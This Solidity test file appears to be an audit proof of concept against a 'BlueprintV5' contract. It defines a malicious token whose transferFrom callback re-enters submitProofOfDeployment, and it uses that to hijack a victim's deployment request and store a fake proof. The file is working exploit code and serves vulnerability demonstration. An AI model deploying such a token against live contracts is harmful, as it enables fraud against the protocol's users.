// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {BlueprintV5} from "../src/BlueprintV5.sol";
import {BlueprintCore} from "../src/BlueprintCore.sol";

contract MaliciousToken_306_L08_r1 {
    BlueprintV5 public blueprint;
    bytes32 public pid;
    bytes32 public rid;
    bool public armed;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(address bp) {
        blueprint = BlueprintV5(bp);
    }

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
    }

    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a;
        return true;
    }

    function becomeWorker(bytes32 _pid, bytes32 _rid) external {
        blueprint.submitDeploymentRequest(_pid, _rid);
    }

    function arm(bytes32 _pid, bytes32 _rid) external {
        pid = _pid;
        rid = _rid;
        armed = true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "bal");
        require(allowance[from][msg.sender] >= amount, "allow");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;
        if (armed) {
            armed = false;
            blueprint.submitProofOfDeployment(pid, rid, "fake_proof");
        }
        return true;
    }
}

contract Exploit_306_L08_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xA77AC);
    MaliciousToken_306_L08_r1 internal token;
    bytes32 internal pid;
    bytes32 internal rid;

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        token = new MaliciousToken_306_L08_r1(address(blueprint));
        _attacker(address(token));

        _setupVictimRequest();

        // Attacker's token picks up the victim's Issued request as worker.
        token.becomeWorker(pid, rid);
        token.arm(pid, rid);

        token.mint(attacker, 100);
        vm.prank(attacker);
        token.approve(address(blueprint), 100);

        // Trigger malicious transferFrom callback -> reentrant submitProofOfDeployment.
        vm.prank(attacker);
        blueprint.payWithERC20(address(token), 1, attacker, blueprint.feeCollectionWalletAddress());

        (BlueprintCore.Status st, ) = blueprint.requestDeploymentStatus(rid);
        assertEq(uint256(st), uint256(BlueprintCore.Status.GeneratedProof), "status not GeneratedProof");
        assertEq(blueprint.getDeploymentProof(rid), "fake_proof", "fake proof not stored");
    }

    function _setupVictimRequest() internal {
        pid = keccak256("victim_project");
        vm.prank(victim);
        rid = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");
    }
}
